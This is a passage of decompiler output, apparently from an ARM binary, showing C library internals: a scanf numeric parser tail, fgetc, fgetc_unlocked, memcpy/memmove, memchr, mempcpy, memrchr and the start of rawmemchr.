        goto LAB_00021ef8;
      }
      iVar4 = __scan_getc(param_2);
      if (-1 < iVar4) {
        uVar12 = 0x10;
        goto LAB_00021ef8;
      }
      goto LAB_000222c8;
    }
LAB_00021ef8:
    if (*param_2 == 0x30) {
      *__dest = '0';
      do {
        __scan_getc(param_2);
      } while (*param_2 == 0x30);
      __dest = __dest + 1;
      bVar1 = true;
    }
    else {
      bVar1 = false;
    }
    iVar4 = DAT_000222f4;
    iVar14 = 0;
    bVar2 = false;
    while( true ) {
      uVar7 = *param_2;
      if (((*(ushort *)(uVar7 * 2 + *(int *)(iVar13 + iVar4)) & 0x10) == 0) ||
         ((uVar12 != 0x10 && ((int)uVar12 <= (int)(uVar7 - 0x30))))) break;
      if ((int)__dest - (int)&local_d3 < 0x41) {
        *__dest = (char)uVar7;
        bVar1 = true;
        bVar2 = true;
        __dest = __dest + 1;
      }
      else {
        iVar14 = iVar14 + 1;
      }
      __scan_getc(param_2);
    }
    if (*(int *)(param_1 + 0x3c) < 8) {
      __scan_ungetc(param_2);
      *__dest = '\0';
      if (bVar1) {
        if (*(char *)(param_1 + 0x44) != '\0') {
          if (local_d3 == '-') {
            iVar6 = 0;
          }
          else if (iVar6 < 6) {
            iVar6 = 1;
          }
          else {
            iVar6 = 0;
          }
          *(int *)(param_1 + 0x34) = *(int *)(param_1 + 0x34) + 1;
          uVar10 = *(undefined4 *)(param_1 + 0x38);
          uVar5 = *(undefined4 *)(param_1 + 0x2c);
          uVar15 = _stdlib_strto_ll(&local_d3,0,uVar12,1 - iVar6);
          _store_inttype(uVar5,uVar10,(int)uVar15,(int)((ulonglong)uVar15 >> 0x20));
        }
        goto LAB_000222d8;
      }
    }
    else {
      for (pbVar9 = (byte *)param_2[0xf]; *pbVar9 != 0; pbVar9 = pbVar9 + 1) {
        if ((uint)*pbVar9 != *param_2) {
          if (pbVar9 <= (byte *)param_2[0xf]) goto LAB_00022128;
          goto LAB_000222c8;
        }
        __scan_getc(param_2);
      }
      strcpy(__dest,(char *)param_2[0xc]);
      __dest = __dest + param_2[0xd];
      if ((!bVar2) && (*param_2 == 0x30)) {
        *__dest = '0';
        iVar14 = iVar14 + 1;
        do {
          __scan_getc(param_2);
          iVar14 = iVar14 + -1;
        } while (*param_2 == 0x30);
        __dest = __dest + 1;
        bVar1 = true;
      }
      iVar6 = DAT_000222f4;
      while( true ) {
        uVar7 = *param_2;
        if (((*(ushort *)(uVar7 * 2 + *(int *)(iVar13 + iVar6)) & 0x10) == 0) ||
           ((uVar12 != 0x10 && ((int)uVar12 <= (int)(uVar7 - 0x30))))) break;
        if ((int)__dest - (int)&local_d3 < 0x41) {
          *__dest = (char)uVar7;
          bVar1 = true;
          __dest = __dest + 1;
        }
        __scan_getc(param_2);
      }
LAB_00022128:
      if (bVar1) {
        if ((*param_2 | 0x20) != 0x65) {
LAB_00022258:
          *__dest = '\0';
          uVar15 = __strtofpmax(&local_d3,auStack_2c,iVar14);
          if (*(char *)(param_1 + 0x44) != '\0') {
            if ((*(uint *)(param_1 + 0x38) & 0x800) == 0) {
              puVar11 = *(undefined8 **)(param_1 + 0x2c);
              if ((*(uint *)(param_1 + 0x38) & 0x400) == 0) {
                uVar5 = __truncdfsf2();
                *(undefined4 *)puVar11 = uVar5;
              }
              else {
                *puVar11 = uVar15;
              }
            }
            else {
              **(undefined8 **)(param_1 + 0x2c) = uVar15;
            }
            *(int *)(param_1 + 0x34) = *(int *)(param_1 + 0x34) + 1;
          }
          __scan_ungetc(param_2);
          goto LAB_000222d8;
        }
        *__dest = (char)*param_2;
        __scan_getc(param_2);
        uVar12 = *param_2;
        if (-1 < (int)uVar12) {
          pcVar3 = __dest + 1;
          if (uVar12 == 0x2d || uVar12 == 0x2b) {
            __dest[1] = (char)uVar12;
            __scan_getc(param_2);
            pcVar3 = __dest + 2;
          }
          __dest = pcVar3;
          if (*param_2 == 0x30) {
            *__dest = '0';
            do {
              __scan_getc(param_2);
            } while (*param_2 == 0x30);
            __dest = __dest + 1;
            bVar8 = 1;
          }
          else {
            bVar8 = 0;
          }
          while( true ) {
            if (9 < *param_2 - 0x30) break;
            if (bVar8 < 0x14) {
              *__dest = (char)*param_2;
              __dest = __dest + 1;
              bVar8 = bVar8 + 1;
            }
            __scan_getc(param_2);
          }
          if (bVar8 != 0) goto LAB_00022258;
        }
      }
      else if (uVar12 != 0x10) {
        uVar12 = *param_2 | 0x20;
        if (uVar12 == 0x69) {
          pbVar9 = (byte *)(iVar13 + DAT_000222f8 + 3);
        }
        else {
          if (uVar12 != 0x6e) goto LAB_000222c8;
          pbVar9 = (byte *)(iVar13 + DAT_000222f8);
        }
        *__dest = (char)*param_2;
        while( true ) {
          __dest = __dest + 1;
          __scan_getc(param_2);
          if ((*param_2 | 0x20) != (uint)*pbVar9) break;
          *__dest = (char)*param_2;
          pbVar9 = pbVar9 + 1;
        }
        if ((*pbVar9 == 0) || (pbVar9 == (byte *)(iVar13 + DAT_000222f8 + 5))) goto LAB_00022258;
      }
LAB_000222c8:
      __scan_ungetc(param_2);
    }
LAB_000222d0:
    uVar5 = 0xfffffffe;
  }
  return uVar5;
}

// ---- fgetc @ 000222fc ----

int fgetc(FILE *__stream)

{
  int iVar1;
  undefined4 uVar2;
  undefined4 extraout_r1;
  undefined4 extraout_r1_00;
  byte *pbVar3;
  int *extraout_r2;
  int *piVar4;
  int *extraout_r2_00;
  int iVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  bool bVar9;
  
  if (__stream->_chain == (_IO_FILE *)0x0) {
    iVar1 = __aeabi_read_tp();
    if (__stream->_old_offset != iVar1 + -0x490) {
      uVar2 = 1;
      piVar4 = &__stream->_fileno;
      do {
        iVar5 = *piVar4;
        bVar9 = true;
        if (iVar5 != 0) goto LAB_0002237c;
        (*(code *)&SUB_ffff0fc0)(0,uVar2);
        uVar2 = extraout_r1;
        piVar4 = extraout_r2;
      } while (!bVar9);
      iVar5 = 0;
LAB_0002237c:
      if (iVar5 != 0) {
        __lll_lock_wait_private(&__stream->_fileno);
      }
      __stream->_old_offset = iVar1 + -0x490;
    }
    pbVar3 = (byte *)__stream->_IO_write_base;
    __stream->_flags2 = __stream->_flags2 + 1;
    if (pbVar3 < __stream->_IO_write_end) {
      uVar8 = (uint)*pbVar3;
      __stream->_IO_write_base = (char *)(pbVar3 + 1);
    }
    else {
      uVar8 = fgetc_unlocked(__stream);
    }
    iVar1 = __stream->_flags2 + -1;
    __stream->_flags2 = iVar1;
    if (iVar1 == 0) {
      __stream->_old_offset = 0;
      do {
        uVar7 = __stream->_fileno;
        uVar2 = 0;
        piVar4 = &__stream->_fileno;
        do {
          uVar6 = *piVar4;
          bVar9 = uVar7 <= uVar6;
          if (uVar6 != uVar7) break;
          (*(code *)&SUB_ffff0fc0)(uVar7,uVar2);
          uVar2 = extraout_r1_00;
          piVar4 = extraout_r2_00;
          uVar6 = uVar7;
        } while (!bVar9);
      } while (uVar6 != uVar7);
      if (1 < (int)uVar6) {
        software_interrupt(0);
      }
    }
  }
  else {
    pbVar3 = (byte *)__stream->_IO_write_base;
    if (pbVar3 < __stream->_IO_write_end) {
      uVar8 = (uint)*pbVar3;
      __stream->_IO_write_base = (char *)(pbVar3 + 1);
    }
    else {
      uVar8 = fgetc_unlocked(__stream);
    }
  }
  return uVar8;
}

// ---- fgetc_unlocked @ 00022440 ----

int fgetc_unlocked(FILE *__stream)

{
  byte bVar1;
  ushort uVar2;
  FILE *pFVar3;
  int iVar4;
  byte *pbVar5;
  byte *pbVar6;
  int iVar7;
  bool bVar8;
  byte local_11 [5];
  
  pbVar5 = (byte *)__stream->_IO_write_base;
  bVar8 = pbVar5 < __stream->_IO_write_end;
  pFVar3 = __stream;
  pbVar6 = pbVar5;
  if (bVar8) {
    pbVar6 = pbVar5 + 1;
    pFVar3 = (FILE *)(uint)*pbVar5;
  }
  iVar7 = DAT_00022564 + 0x22464;
  if (bVar8) {
    __stream->_IO_write_base = (char *)pbVar6;
    return (int)pFVar3;
  }
  if ((0x80 < ((ushort)__stream->_flags & 0x83)) ||
     (iVar4 = __stdio_trans2r_o(pFVar3,0x80), iVar4 == 0)) {
    uVar2 = (ushort)__stream->_flags;
    if ((uVar2 & 2) != 0) {
      bVar1 = __stream->_shortbuf[(uVar2 & 1) * 4 + -0x23];
      __stream->_IO_backup_base = (char *)0x0;
      *(ushort *)&__stream->_flags = uVar2 - 1;
      return (uint)bVar1;
    }
    pbVar6 = (byte *)__stream->_IO_write_base;
    if ((byte *)__stream->_IO_write_ptr != pbVar6) {
      bVar1 = *pbVar6;
      __stream->_IO_write_base = (char *)(pbVar6 + 1);
      return (uint)bVar1;
    }
    if (__stream->_IO_read_ptr == (char *)0xfffffffe) {
      *(ushort *)&__stream->_flags = uVar2 | 4;
      return -1;
    }
    if ((uVar2 & 0x300) != 0) {
      fflush_unlocked(*(FILE **)(iVar7 + DAT_00022568));
    }
    if (__stream->_IO_read_base == __stream->_IO_read_end) {
      iVar7 = __stdio_READ(__stream,local_11,1);
      if (iVar7 != 0) {
        return (uint)local_11[0];
      }
    }
    else {
      __stream->_IO_write_end = __stream->_IO_read_end;
      iVar7 = __stdio_rfill(__stream);
      if (iVar7 != 0) {
        __stream->_IO_write_end = __stream->_IO_write_ptr;
        bVar1 = *__stream->_IO_write_base;
        __stream->_IO_write_base = __stream->_IO_write_base + 1;
        return (uint)bVar1;
      }
    }
  }
  return -1;
}

// ---- _memcpy @ 00022570 ----
undefined8 _memcpy(uint *param_1,uint *param_2,int param_3,uint param_4)

{
  byte bVar1;
  byte *pbVar2;
  uint *puVar3;
  byte *pbVar4;
  byte *pbVar5;
  uint *puVar6;
  uint *puVar7;
  uint *puVar8;
  int iVar9;
  int iVar10;
  int iVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  bool bVar17;
  bool bVar18;
  
  if (param_2 < param_1) {
    param_2 = (uint *)((int)param_2 + param_3);
    param_1 = (uint *)((int)param_1 + param_3);
    iVar9 = param_3 + -4;
    iVar11 = iVar9;
    if (param_3 < 4) goto LAB_00022854;
    uVar13 = (uint)param_1 & 3;
    if (uVar13 != 0) {
      bVar1 = *(byte *)((int)param_2 + -1);
      *(byte *)((int)param_1 + -1) = bVar1;
      puVar6 = (uint *)((int)param_1 + -1);
      puVar3 = (uint *)((int)param_2 + -1);
      if (1 < uVar13) {
        bVar1 = *(byte *)((int)param_2 + -2);
        *(byte *)((int)param_1 + -2) = bVar1;
        puVar6 = (uint *)((int)param_1 + -2);
        puVar3 = (uint *)((int)param_2 + -2);
      }
      param_2 = puVar3;
      param_1 = puVar6;
      if (2 < uVar13) {
        param_2 = (uint *)((int)param_2 + -1);
        bVar1 = *(byte *)param_2;
      }
      param_4 = (uint)bVar1;
      if (2 < uVar13) {
        param_1 = (uint *)((int)param_1 + -1);
        *(byte *)param_1 = bVar1;
      }
      iVar11 = iVar9 - uVar13;
      bVar17 = iVar9 < (int)uVar13;
      iVar9 = iVar11;
      if (bVar17) goto LAB_00022854;
    }
    uVar13 = (uint)param_2 & 3;
    if (uVar13 == 0) {
      iVar10 = iVar9 + -8;
      if (7 < iVar9) {
        iVar9 = iVar9 + -0x1c;
        iVar11 = iVar9;
        if (0x13 < iVar10) {
          do {
            uVar16 = param_2[-2];
            uVar14 = param_2[-3];
            uVar13 = param_2[-4];
            param_1[-1] = param_2[-1];
            param_1[-2] = uVar16;
            param_1[-3] = uVar14;
            param_1[-4] = uVar13;
            puVar6 = param_2 + -5;
            uVar14 = param_2[-6];
            uVar13 = param_2[-7];
            param_2 = param_2 + -8;
            param_4 = *param_2;
            param_1[-5] = *puVar6;
            param_1[-6] = uVar14;
            param_1[-7] = uVar13;
            param_1 = param_1 + -8;
            *param_1 = param_4;
            iVar9 = iVar11 + -0x20;
            bVar17 = 0x1f < iVar11;
            iVar11 = iVar9;
          } while (bVar17);
        }
        if (iVar9 + 0x10 < 0 == SCARRY4(iVar9,0x10)) {
          puVar6 = param_2 + -1;
          uVar14 = param_2[-2];
          uVar13 = param_2[-3];
          param_2 = param_2 + -4;
          param_4 = *param_2;
          param_1[-1] = *puVar6;
          param_1[-2] = uVar14;
          param_1[-3] = uVar13;
          param_1 = param_1 + -4;
          *param_1 = param_4;
          iVar9 = iVar9 + -0x10;
        }
        iVar10 = iVar9 + 0x14;
        if (iVar10 < 0 == SCARRY4(iVar9,0x14)) {
          puVar6 = param_2 + -1;
          uVar13 = param_2[-2];
          param_2 = param_2 + -3;
          param_4 = *param_2;
          param_1[-1] = *puVar6;
          param_1[-2] = uVar13;
          param_1 = param_1 + -3;
          *param_1 = param_4;
          iVar10 = iVar9 + 8;
        }
      }
      iVar11 = iVar10 + 8;
      if (iVar11 < 0 == SCARRY4(iVar10,8)) {
        if (iVar11 < 4) {
          param_2 = param_2 + -1;
          param_4 = *param_2;
        }
        if (iVar10 + 4 < 0 == SBORROW4(iVar11,4)) {
          puVar6 = param_2 + -1;
          param_2 = param_2 + -2;
          uVar13 = *param_2;
          param_1[-1] = *puVar6;
          param_1 = param_1 + -2;
          *param_1 = uVar13;
          iVar11 = iVar10;
        }
        else {
          param_1 = param_1 + -1;
          *param_1 = param_4;
          iVar11 = iVar10 + 4;
        }
      }
      goto LAB_00022854;
    }
    param_2 = (uint *)((uint)param_2 & 0xfffffffc);
    uVar14 = *param_2;
    if (1 < uVar13) {
      if (uVar13 == 2) {
        if (iVar9 < 0xc) {
LAB_00022974:
          do {
            uVar13 = uVar14 << 0x10;
            param_2 = param_2 + -1;
            uVar14 = *param_2;
            param_1 = param_1 + -1;
            *param_1 = uVar13 | uVar14 >> 0x10;
            iVar11 = iVar9 + -4;
            bVar17 = 3 < iVar9;
            iVar9 = iVar11;
          } while (bVar17);
        }
        else {
          iVar9 = iVar9 + -0xc;
          do {
            iVar10 = iVar9;
            uVar13 = uVar14 << 0x10;
            uVar15 = param_2[-1];
            uVar12 = param_2[-2];
            uVar16 = param_2[-3];
            param_2 = param_2 + -4;
            uVar14 = *param_2;
            param_1[-1] = uVar13 | uVar15 >> 0x10;
            param_1[-2] = uVar15 << 0x10 | uVar12 >> 0x10;
            param_1[-3] = uVar12 << 0x10 | uVar16 >> 0x10;
            param_1 = param_1 + -4;
            *param_1 = uVar16 << 0x10 | uVar14 >> 0x10;
            iVar9 = iVar10 + -0x10;
          } while (0xf < iVar10);
          iVar11 = iVar10 + -4;
          iVar9 = iVar11;
          if (iVar11 < 0 == SCARRY4(iVar10 + -0x10,0xc)) goto LAB_00022974;
        }
        param_2 = (uint *)((int)param_2 + 2);
        goto LAB_00022854;
      }
      if (iVar9 < 0xc) {
LAB_00022908:
        do {
          uVar13 = uVar14 << 8;
          param_2 = param_2 + -1;
          uVar14 = *param_2;
          param_1 = param_1 + -1;
          *param_1 = uVar13 | uVar14 >> 0x18;
          iVar11 = iVar9 + -4;
          bVar17 = 3 < iVar9;
          iVar9 = iVar11;
        } while (bVar17);
      }
      else {
        iVar9 = iVar9 + -0xc;
        do {
          iVar10 = iVar9;
          uVar13 = uVar14 << 8;
          uVar15 = param_2[-1];
          uVar12 = param_2[-2];
          uVar16 = param_2[-3];
          param_2 = param_2 + -4;
          uVar14 = *param_2;
          param_1[-1] = uVar13 | uVar15 >> 0x18;
          param_1[-2] = uVar15 << 8 | uVar12 >> 0x18;
          param_1[-3] = uVar12 << 8 | uVar16 >> 0x18;
          param_1 = param_1 + -4;
          *param_1 = uVar16 << 8 | uVar14 >> 0x18;
          iVar9 = iVar10 + -0x10;
        } while (0xf < iVar10);
        iVar11 = iVar10 + -4;
        iVar9 = iVar11;
        if (iVar11 < 0 == SCARRY4(iVar10 + -0x10,0xc)) goto LAB_00022908;
      }
      param_2 = (uint *)((int)param_2 + 3);
      goto LAB_00022854;
    }
    if (iVar9 < 0xc) {
LAB_000229e0:
      do {
        uVar13 = uVar14 << 0x18;
        param_2 = param_2 + -1;
        uVar14 = *param_2;
        param_1 = param_1 + -1;
        *param_1 = uVar13 | uVar14 >> 8;
        iVar11 = iVar9 + -4;
        bVar17 = 3 < iVar9;
        iVar9 = iVar11;
      } while (bVar17);
    }
    else {
      iVar9 = iVar9 + -0xc;
      do {
        iVar10 = iVar9;
        uVar13 = uVar14 << 0x18;
        uVar15 = param_2[-1];
        uVar12 = param_2[-2];
        uVar16 = param_2[-3];
        param_2 = param_2 + -4;
        uVar14 = *param_2;
        param_1[-1] = uVar13 | uVar15 >> 8;
        param_1[-2] = uVar15 << 0x18 | uVar12 >> 8;
        param_1[-3] = uVar12 << 0x18 | uVar16 >> 8;
        param_1 = param_1 + -4;
        *param_1 = uVar16 << 0x18 | uVar14 >> 8;
        iVar9 = iVar10 + -0x10;
      } while (0xf < iVar10);
      iVar11 = iVar10 + -4;
      iVar9 = iVar11;
      if (iVar11 < 0 == SCARRY4(iVar10 + -0x10,0xc)) goto LAB_000229e0;
    }
    param_2 = (uint *)((int)param_2 + 1);
LAB_00022854:
    iVar9 = iVar11 + 4;
    if (iVar11 != -4) {
      bVar17 = iVar11 + 2 < 0;
      pbVar4 = (byte *)((int)param_2 + -1);
      bVar1 = *pbVar4;
      pbVar2 = (byte *)((int)param_1 + -1);
      *pbVar2 = bVar1;
      if (1 < iVar9) {
        pbVar4 = (byte *)((int)param_2 + -2);
        bVar1 = *pbVar4;
      }
      if (bVar17 == SBORROW4(iVar9,2)) {
        pbVar2 = (byte *)((int)param_1 + -2);
        *pbVar2 = bVar1;
      }
      if (iVar9 != 2 && bVar17 == SBORROW4(iVar9,2)) {
        pbVar4 = pbVar4 + -1;
        pbVar2 = pbVar2 + -1;
        *pbVar2 = *pbVar4;
      }
      return CONCAT44(pbVar4,pbVar2);
    }
    return CONCAT44(param_2,param_1);
  }
  if (param_2 == param_1) {
    return CONCAT44(param_2,param_1);
  }
  iVar9 = param_3 + -4;
  puVar6 = param_1;
  iVar11 = iVar9;
  if (param_3 < 4) goto LAB_0002260c;
  if (((uint)param_1 & 3) == 0) {
    uVar13 = (uint)param_2 & 3;
    puVar3 = param_1;
  }
  else {
    iVar11 = -((uint)param_1 & 3);
    iVar10 = iVar11 + 4;
    bVar18 = SBORROW4(iVar10,2);
    bVar17 = iVar11 + 2 < 0;
    bVar1 = (byte)*param_2;
    *(byte *)param_1 = bVar1;
    puVar6 = (uint *)((int)param_2 + 1);
    if (1 < iVar10) {
      puVar6 = (uint *)((int)param_2 + 2);
      bVar1 = *(byte *)((int)param_2 + 1);
    }
    puVar3 = (uint *)((int)param_1 + 1);
    if (bVar17 == bVar18) {
      puVar3 = (uint *)((int)param_1 + 2);
      *(byte *)((int)param_1 + 1) = bVar1;
    }
    param_2 = puVar6;
    if (iVar10 != 2 && bVar17 == bVar18) {
      param_2 = (uint *)((int)puVar6 + 1);
      bVar1 = (byte)*puVar6;
    }
    param_4 = (uint)bVar1;
    puVar6 = puVar3;
    if (iVar10 != 2 && bVar17 == bVar18) {
      puVar6 = (uint *)((int)puVar3 + 1);
      *(byte *)puVar3 = bVar1;
    }
    iVar11 = iVar9 - iVar10;
    if (iVar9 < iVar10) goto LAB_0002260c;
    uVar13 = (uint)param_2 & 3;
    iVar9 = iVar11;
    puVar3 = puVar6;
  }
  if (uVar13 == 0) {
    iVar10 = iVar9 + -8;
    if (7 < iVar9) {
      iVar9 = iVar9 + -0x1c;
      if (0x13 < iVar10) {
        do {
          iVar11 = iVar9;
          puVar7 = param_2;
          puVar6 = puVar3;
          uVar13 = puVar7[1];
          uVar14 = puVar7[2];
          uVar16 = puVar7[3];
          *puVar6 = *puVar7;
          puVar6[1] = uVar13;
          puVar6[2] = uVar14;
          puVar6[3] = uVar16;
          param_4 = puVar7[4];
          uVar13 = puVar7[5];
          uVar14 = puVar7[6];
          uVar16 = puVar7[7];
          param_2 = puVar7 + 8;
          puVar6[4] = param_4;
          puVar6[5] = uVar13;
          puVar6[6] = uVar14;
          puVar6[7] = uVar16;
          puVar3 = puVar6 + 8;
          iVar9 = iVar11 + -0x20;
        } while (0x1f < iVar11);
        if (iVar11 + -0x10 < 0 == SCARRY4(iVar9,0x10)) {
          param_4 = *param_2;
          uVar13 = puVar7[9];
          uVar14 = puVar7[10];
          uVar16 = puVar7[0xb];
          param_2 = puVar7 + 0xc;
          *puVar3 = param_4;
          puVar6[9] = uVar13;
          puVar6[10] = uVar14;
          puVar6[0xb] = uVar16;
          puVar3 = puVar6 + 0xc;
          iVar9 = iVar11 + -0x30;
        }
      }
      bVar18 = SCARRY4(iVar9,0x14);
      iVar10 = iVar9 + 0x14;
      bVar17 = iVar10 < 0;
      do {
        if (bVar17 == bVar18) {
          param_4 = *param_2;
          uVar13 = param_2[1];
          uVar14 = param_2[2];
          param_2 = param_2 + 3;
          *puVar3 = param_4;
          puVar3[1] = uVar13;
          puVar3[2] = uVar14;
          puVar3 = puVar3 + 3;
          bVar18 = SBORROW4(iVar10,0xc);
          iVar10 = iVar10 + -0xc;
          bVar17 = iVar10 < 0;
        }
      } while (bVar17 == bVar18);
    }
    iVar11 = iVar10 + 8;
    puVar6 = puVar3;
    if (iVar11 < 0 == SCARRY4(iVar10,8)) {
      if (iVar11 < 4) {
        param_4 = *param_2;
        param_2 = param_2 + 1;
      }
      if (iVar10 + 4 < 0 == SBORROW4(iVar11,4)) {
        uVar13 = *param_2;
        uVar14 = param_2[1];
        param_2 = param_2 + 2;
        *puVar3 = uVar13;
        puVar3[1] = uVar14;
        puVar6 = puVar3 + 2;
        iVar11 = iVar10;
      }
      else {
        puVar6 = puVar3 + 1;
        *puVar3 = param_4;
        iVar11 = iVar10 + 4;
      }
    }
    goto LAB_0002260c;
  }
  puVar7 = (uint *)((uint)param_2 & 0xfffffffc) + 1;
  uVar14 = *(uint *)((uint)param_2 & 0xfffffffc);
  if (uVar13 < 3) {
    if (uVar13 == 2) {
      puVar8 = puVar7;
      if (iVar9 < 0xc) {
LAB_00022738:
        do {
          uVar13 = uVar14 >> 0x10;
          puVar7 = puVar8 + 1;
          uVar14 = *puVar8;
          puVar6 = puVar3 + 1;
          *puVar3 = uVar13 | uVar14 << 0x10;
          iVar11 = iVar9 + -4;
          bVar17 = 3 < iVar9;
          puVar3 = puVar6;
          puVar8 = puVar7;
          iVar9 = iVar11;
        } while (bVar17);
      }
      else {
        iVar9 = iVar9 + -0xc;
        do {
          iVar10 = iVar9;
          uVar13 = uVar14 >> 0x10;
          uVar16 = *puVar7;
          uVar12 = puVar7[1];
          uVar15 = puVar7[2];
          uVar14 = puVar7[3];
          puVar7 = puVar7 + 4;
          *puVar3 = uVar13 | uVar16 << 0x10;
          puVar3[1] = uVar16 >> 0x10 | uVar12 << 0x10;
          puVar3[2] = uVar12 >> 0x10 | uVar15 << 0x10;
          puVar3[3] = uVar15 >> 0x10 | uVar14 << 0x10;
          puVar3 = puVar3 + 4;
          iVar9 = iVar10 + -0x10;
        } while (0xf < iVar10);
        iVar11 = iVar10 + -4;
        puVar6 = puVar3;
        puVar8 = puVar7;
        iVar9 = iVar11;
        if (iVar11 < 0 == SCARRY4(iVar10 + -0x10,0xc)) goto LAB_00022738;
      }
      param_2 = (uint *)((int)puVar7 + -2);
      goto LAB_0002260c;
    }
    puVar8 = puVar7;
    if (iVar9 < 0xc) {
LAB_000226cc:
      do {
        uVar13 = uVar14 >> 8;
        puVar7 = puVar8 + 1;
        uVar14 = *puVar8;
        puVar6 = puVar3 + 1;
        *puVar3 = uVar13 | uVar14 << 0x18;
        iVar11 = iVar9 + -4;
        bVar17 = 3 < iVar9;
        puVar3 = puVar6;
        puVar8 = puVar7;
        iVar9 = iVar11;
      } while (bVar17);
    }
    else {
      iVar9 = iVar9 + -0xc;
      do {
        iVar10 = iVar9;
        uVar13 = uVar14 >> 8;
        uVar16 = *puVar7;
        uVar12 = puVar7[1];
        uVar15 = puVar7[2];
        uVar14 = puVar7[3];
        puVar7 = puVar7 + 4;
        *puVar3 = uVar13 | uVar16 << 0x18;
        puVar3[1] = uVar16 >> 8 | uVar12 << 0x18;
        puVar3[2] = uVar12 >> 8 | uVar15 << 0x18;
        puVar3[3] = uVar15 >> 8 | uVar14 << 0x18;
        puVar3 = puVar3 + 4;
        iVar9 = iVar10 + -0x10;
      } while (0xf < iVar10);
      iVar11 = iVar10 + -4;
      puVar6 = puVar3;
      puVar8 = puVar7;
      iVar9 = iVar11;
      if (iVar11 < 0 == SCARRY4(iVar10 + -0x10,0xc)) goto LAB_000226cc;
    }
    param_2 = (uint *)((int)puVar7 + -3);
    goto LAB_0002260c;
  }
  puVar8 = puVar7;
  if (iVar9 < 0xc) {
LAB_000227a4:
    do {
      uVar13 = uVar14 >> 0x18;
      puVar7 = puVar8 + 1;
      uVar14 = *puVar8;
      puVar6 = puVar3 + 1;
      *puVar3 = uVar13 | uVar14 << 8;
      iVar11 = iVar9 + -4;
      bVar17 = 3 < iVar9;
      puVar3 = puVar6;
      puVar8 = puVar7;
      iVar9 = iVar11;
    } while (bVar17);
  }
  else {
    iVar9 = iVar9 + -0xc;
    do {
      iVar10 = iVar9;
      uVar13 = uVar14 >> 0x18;
      uVar16 = *puVar7;
      uVar12 = puVar7[1];
      uVar15 = puVar7[2];
      uVar14 = puVar7[3];
      puVar7 = puVar7 + 4;
      *puVar3 = uVar13 | uVar16 << 8;
      puVar3[1] = uVar16 >> 0x18 | uVar12 << 8;
      puVar3[2] = uVar12 >> 0x18 | uVar15 << 8;
      puVar3[3] = uVar15 >> 0x18 | uVar14 << 8;
      puVar3 = puVar3 + 4;
      iVar9 = iVar10 + -0x10;
    } while (0xf < iVar10);
    iVar11 = iVar10 + -4;
    puVar6 = puVar3;
    puVar8 = puVar7;
    iVar9 = iVar11;
    if (iVar11 < 0 == SCARRY4(iVar10 + -0x10,0xc)) goto LAB_000227a4;
  }
  param_2 = (uint *)((int)puVar7 + -1);
LAB_0002260c:
  iVar9 = iVar11 + 4;
  if (iVar11 != -4) {
    bVar17 = iVar11 + 2 < 0;
    bVar1 = (byte)*param_2;
    *(byte *)puVar6 = bVar1;
    pbVar4 = (byte *)((int)param_2 + 1);
    if (1 < iVar9) {
      pbVar4 = (byte *)((int)param_2 + 2);
      bVar1 = *(byte *)((int)param_2 + 1);
    }
    pbVar2 = (byte *)((int)puVar6 + 1);
    if (bVar17 == SBORROW4(iVar9,2)) {
      pbVar2 = (byte *)((int)puVar6 + 2);
      *(byte *)((int)puVar6 + 1) = bVar1;
    }
    pbVar5 = pbVar4;
    if (iVar9 != 2 && bVar17 == SBORROW4(iVar9,2)) {
      pbVar5 = pbVar4 + 1;
      *pbVar2 = *pbVar4;
    }
    return CONCAT44(pbVar5,param_1);
  }
  return CONCAT44(param_2,param_1);
}

// ---- memchr @ 00022a00 ----

void * memchr(void *__s,int __c,size_t __n)

{
  uint *puVar1;
  uint *puVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  bool bVar6;
  
  uVar3 = __c & 0xff;
  for (; (__n != 0 && (((uint)__s & 3) != 0)); __s = (void *)((int)__s + 1)) {
    if ((byte)*__s == uVar3) {
      return (uint *)__s;
    }
    __n = __n - 1;
  }
  uVar4 = uVar3 | uVar3 << 8;
  do {
    puVar1 = (uint *)__s;
    if (__n < 4) {
      while( true ) {
        bVar6 = __n == 0;
        __n = __n - 1;
        if (bVar6) {
          return (void *)0x0;
        }
        if ((byte)*puVar1 == uVar3) break;
        puVar1 = (uint *)((int)puVar1 + 1);
      }
      return puVar1;
    }
    uVar5 = (uVar4 | uVar4 << 0x10) ^ *puVar1;
    __n = __n - 4;
    __s = puVar1 + 1;
  } while ((((~uVar5 ^ uVar5 + DAT_00022ae8) & DAT_00022aec) == 0) ||
          ((((puVar2 = puVar1, (byte)*puVar1 != uVar3 &&
             (puVar2 = (uint *)((int)puVar1 + 1), *(byte *)((int)puVar1 + 1) != uVar3)) &&
            (puVar2 = (uint *)((int)puVar1 + 2), *(byte *)((int)puVar1 + 2) != uVar3)) &&
           (puVar2 = (uint *)((int)puVar1 + 3), *(byte *)((int)puVar1 + 3) != uVar3))));
  return puVar2;
}

// ---- mempcpy @ 00022af0 ----

void * mempcpy(void *__dest,void *__src,size_t __n)

{
  memcpy();
  return (void *)((int)__dest + __n);
}

// ---- memrchr @ 00022b14 ----

void * memrchr(void *__s,int __c,size_t __n)

{
  uint *puVar1;
  uint *puVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  bool bVar6;
  
  uVar3 = __c & 0xff;
  puVar1 = (uint *)((int)__s + __n);
  while ((__n != 0 && (((uint)puVar1 & 3) != 0))) {
    puVar1 = (uint *)((int)puVar1 + -1);
    if (*(byte *)puVar1 == uVar3) {
      return puVar1;
    }
    __n = __n - 1;
  }
  uVar4 = uVar3 | uVar3 << 8;
  while( true ) {
    do {
      puVar2 = puVar1;
      if (__n < 4) {
        do {
          bVar6 = __n == 0;
          __n = __n - 1;
          if (bVar6) {
            return (void *)0x0;
          }
          puVar2 = (uint *)((int)puVar2 + -1);
        } while (*(byte *)puVar2 != uVar3);
        return puVar2;
      }
      puVar1 = puVar2 + -1;
      uVar5 = (uVar4 | uVar4 << 0x10) ^ *puVar1;
      __n = __n - 4;
    } while (((~uVar5 ^ uVar5 + DAT_00022bec) & DAT_00022bf0) == 0);
    if (*(byte *)((int)puVar2 + -1) == uVar3) {
      return (byte *)((int)puVar2 + -1);
    }
    if (*(byte *)((int)puVar2 + -2) == uVar3) {
      return (byte *)((int)puVar2 + -2);
    }
    if (*(byte *)((int)puVar2 + -3) == uVar3) break;
    if ((byte)*puVar1 == uVar3) {
      return puVar1;
    }
  }
  return (byte *)((int)puVar2 + -3);
}

// ---- rawmemchr @ 00022bf4 ----

void * rawmemchr(void *__s,int __c)

{
  uint *puVar1;
  uint uVar2;
  uint uVar3;
